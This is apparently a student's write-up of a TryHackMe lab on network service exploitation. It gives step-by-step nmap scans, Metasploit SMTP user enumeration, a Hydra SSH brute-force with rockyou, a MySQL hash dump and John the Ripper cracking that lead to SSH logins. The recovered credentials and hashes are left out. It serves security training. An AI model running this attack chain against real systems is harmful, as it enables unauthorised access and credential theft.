# TryHackMe - Network Services 2

## Overview

This room focuses on the enumeration and exploitation of network services, including NFS, SMTP and MySQL.

The lab demonstrates how exposed network services can be enumerated to identify useful information, credentials and potential attack paths.

---

## Objectives

- Enumerate network services
- Identify service versions
- Enumerate NFS shares
- Enumerate SMTP users
- Obtain SSH credentials
- Enumerate MySQL
- Dump MySQL schema and password hashes
- Crack a password hash
- Access the target through SSH

---

## Tools Used

- Nmap
- Metasploit Framework
- Hydra
- John the Ripper
- SSH
- NFS utilities
- MySQL

---

## 1. NFS Enumeration

### Port Scanning

First, I performed a full TCP port scan against the target:

```bash
nmap -p- <TARGET_IP>
```

The purpose of this scan was to identify all open TCP ports on the target machine.

After identifying the open ports, service and version detection was performed:

```bash
nmap -sV -p <OPEN_PORTS> <TARGET_IP>
```

This provided information about the services running on the target.

### NFS Enumeration

NFS was identified as one of the services running on the target.

The available NFS exports were enumerated using:

```bash
showmount -e <TARGET_IP>
```

This command displays the NFS shares exported by the target.

The permissions and configuration of the exposed NFS share were then investigated.

---

## 2. SMTP Enumeration

### Identifying SMTP

The SMTP service was checked using Nmap:

```bash
nmap -Pn -sV -p 25 <TARGET_IP>
```

The scan identified:

```text
25/tcp open smtp Postfix smtpd
```

The SMTP service was running Postfix.

### SMTP Version Enumeration

Metasploit was started:

```bash
msfconsole
```

The SMTP version scanner was searched:

```text
search smtp_version
```

The module was selected:

```text
use auxiliary/scanner/smtp/smtp_version
```

The target was configured:

```text
set RHOSTS <TARGET_IP>
```

The module was then executed:

```text
run
```

The SMTP banner revealed the hostname and Postfix information.

---

### SMTP User Enumeration

The SMTP enumeration module was searched:

```text
search smtp_enum
```

The module was selected:

```text
use auxiliary/scanner/smtp/smtp_enum
```

The available options were checked:

```text
options
```

The username wordlist was configured:

```text
set USER_FILE /usr/share/seclists/Usernames/top-usernames-shortlist.txt
```

The target was configured:

```text
set RHOSTS <TARGET_IP>
```

The enumeration was then executed:

```text
run
```

The scan identified a valid SMTP username:

```text
administrator
```

This username was useful for the next stage of the attack.

---

## 3. SSH Credential Discovery

After obtaining a valid username, SSH was investigated.

The SSH service was identified during the initial enumeration.

A password wordlist was prepared using the RockYou wordlist:

```bash
sudo gzip -d /usr/share/wordlists/rockyou.txt.gz
```

The resulting wordlist was:

```text
/usr/share/wordlists/rockyou.txt
```

Hydra was then used to test the discovered username against the SSH service:

```bash
hydra -l administrator -P /usr/share/wordlists/rockyou.txt <TARGET_IP> ssh
```

A valid SSH credential was identified.

> Credentials discovered during the lab are intentionally not included in this public write-up.

---

## 4. SSH Access

After obtaining valid SSH credentials, the target was accessed through SSH:

```bash
ssh administrator@<TARGET_IP>
```

After successful authentication, the remote Linux system was accessible.

The contents of the relevant file were then inspected using:

```bash
cat smtp.txt
```

This demonstrated how credentials discovered through one network service could be used to gain access through another service.

---

## 5. MySQL Enumeration

MySQL was identified as another exposed network service.

The service was verified using Nmap:

```bash
nmap -Pn -sV -p 3306 <TARGET_IP>
```

The scan identified MySQL running on port `3306`.

Metasploit was then started:

```bash
msfconsole
```

The MySQL SQL module was searched:

```text
search mysql_sql
```

The module was selected:

```text
use auxiliary/admin/mysql/mysql_sql
```

The available options were checked:

```text
options
```

The credentials provided by the lab scenario were configured:

```text
set RHOSTS <TARGET_IP>
set USERNAME root
set PASSWORD password
```

The module was executed:

```text
run
```

The module successfully connected to the MySQL server and returned the MySQL version.

---

## 6. Enumerating MySQL Databases

The SQL query was changed to:

```text
set SQL "show databases"
```

The module was then executed:

```text
run
```

The database enumeration returned the available MySQL databases, including:

```text
information_schema
mysql
performance_schema
sys
```

This demonstrated that authenticated MySQL access could be used to enumerate the database structure.

---

## 7. MySQL Schema Enumeration

The MySQL schema dump module was searched:

```text
search mysql_schemadump
```

The module was selected:

```text
use auxiliary/scanner/mysql/mysql_schemadump
```

The relevant options were configured:

```text
set RHOSTS <TARGET_IP>
set USERNAME root
set PASSWORD password
```

The module was then executed:

```text
run
```

The module enumerated database tables and their columns.

The final table returned by the schema dump was:

```text
x$waits_global_by_latency
```

---

## 8. MySQL Password Hash Enumeration

The MySQL hash dump module was searched:

```text
search mysql_hashdump
```

The module was selected:

```text
use auxiliary/scanner/mysql/mysql_hashdump
```

The target and credentials were configured:

```text
set RHOSTS <TARGET_IP>
set USERNAME root
set PASSWORD password
```

The module was then executed:

```text
run
```

The hash dump revealed MySQL user accounts and their password hashes.

A non-default user identified during enumeration was:

```text
carl
```

The password hash associated with the account was extracted for offline password-cracking analysis.

> Password hashes and recovered passwords are intentionally omitted from this public repository.

---

## 9. Password Cracking

The recovered hash was saved to a local file:

```bash
nano hash.txt
```

John the Ripper was then used against the hash:

```bash
john hash.txt
```

After the cracking process completed, the recovered password could be displayed using:

```bash
john --show hash.txt
```

This demonstrated the security risk of weak and reused passwords.

---

## 10. SSH Access as the Discovered User

After recovering the password for the discovered account, SSH access was attempted:

```bash
ssh carl@<TARGET_IP>
```

After successful authentication, the user's home directory was enumerated:

```bash
ls
```

The relevant file was then read:

```bash
cat mysql.txt
```

This completed the MySQL exploitation chain.

---

## 11. Attack Chain

The overall path I followed was:

```text
Nmap → Service Enumeration → SMTP User Enumeration
→ SSH Credential Discovery → SSH Access
→ MySQL Enumeration → Hash Dump
→ Password Cracking → SSH Access
```

---

## 12. Key Takeaways

- Service enumeration is important before trying to exploit a target.
- SMTP can be useful for finding valid usernames.
- Credentials found on one service may work on another service.
- Weak passwords can be cracked if their hashes are exposed.
- MySQL enumeration can reveal useful information about users and databases.

---

## Conclusion

This room gave me hands-on practice with Nmap, Metasploit, SMTP,
SSH and MySQL enumeration.

The main thing I learned was how different services can be
enumerated separately and then chained together to gain access
to the target.